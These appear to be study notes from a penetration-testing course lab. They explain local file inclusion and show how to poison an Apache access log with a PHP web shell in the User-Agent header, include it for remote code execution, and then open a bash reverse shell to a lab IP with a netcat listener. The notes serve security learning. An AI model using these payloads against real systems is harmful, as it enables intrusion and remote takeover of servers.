

### 🔍 LFI vs Directory Traversal

- **Directory Traversal**: Reads arbitrary files outside the web root.
    
- **LFI**: Includes files in the server's execution context. Can lead to **code execution**.
    
- Including files like `admin.php` with LFI **executes** them, unlike directory traversal, which only displays them.
    

---

### ⚙️ LFI + Log Poisoning = Code Execution

#### 🧪 Goal

Use **Log Poisoning** to achieve **Remote Code Execution (RCE)** via LFI.

#### 📁 Setup

- Apache logs are stored in: `/var/log/apache2/access.log`
    
- Access this file through a known LFI vulnerability using the `page` parameter:
    

```
curl http://mountaindesserts.com/meteor/index.php?page=../../../../../../../../../var/log/apache2/access.log
```

- Look for user-controlled values (like User-Agent) that are written to the log.
    

---

### 🐞 Step-by-Step: Exploiting LFI with Log Poisoning

1. **Modify the User-Agent header in Burp**:
    

```
<?php echo system($_GET['cmd']); ?>
```

- This PHP snippet is written to `access.log`.
    

2. **Trigger the write**:
    

- Send a request to a valid page with the malicious User-Agent.
    

3. **Include the log file via LFI**:
    

```
page=../../../../../../../../../var/log/apache2/access.log
```

4. **Add a command to the URL**:
    

```
cmd=ps
```

5. **Avoid re-poisoning**:
    

- Remove the User-Agent header in the LFI request to prevent double execution.
    

6. **Handle Space Issues**:
    

- Use URL encoding:
    

```
ls -la → ls%20-la
```

- Or use IFS-based tricks.
    

---

### 🔁 From LFI to Reverse Shell

#### 🧨 Reverse Shell Payload
```
bash -i >& /dev/tcp/192.168.119.3/4444 0>&1
```

> Listing 17 - Bash reverse shell one-liner

Since we'll execute our command through the PHP _system_ function, we should be aware that the command may be executed via the [_Bourne Shell_](https://en.wikipedia.org/wiki/Bourne_shell), also known as _sh_, rather than Bash. The reverse shell one-liner in Listing 17 contains syntax that is not supported by the Bourne Shell. To ensure the reverse shell is executed via Bash, we need to modify the reverse shell command. We can do this by providing the reverse shell one-liner as argument to **bash -c**, which executes a command with Bash.

```
bash -c "bash -i >& /dev/tcp/192.168.119.3/4444 0>&1"
```

- Encode for URL:
    

```
bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.119.3%2F4444%200%3E%261%22
```

#### 🖥️ Start Listener

```
nc -nvlp 4444
```

#### ✅ Result

- Shell received:
    

```
www-data@target:/var/www/html/meteor$
```

---

### 🪟 LFI on Windows

- File paths differ: `C:\xampp\apache\logs\access.log`
    
- PHP payloads remain the same (e.g., `<?php echo system($_GET['cmd']); ?>`).
    

### 🌐 LFI Beyond PHP

- Exploitable in: Perl, ASP, JSP, Node.js
    
- Technique similar: Inject code → Include file → Execute
    

> 🧠 PHP is most vulnerable to LFI. Other languages may have protections by default.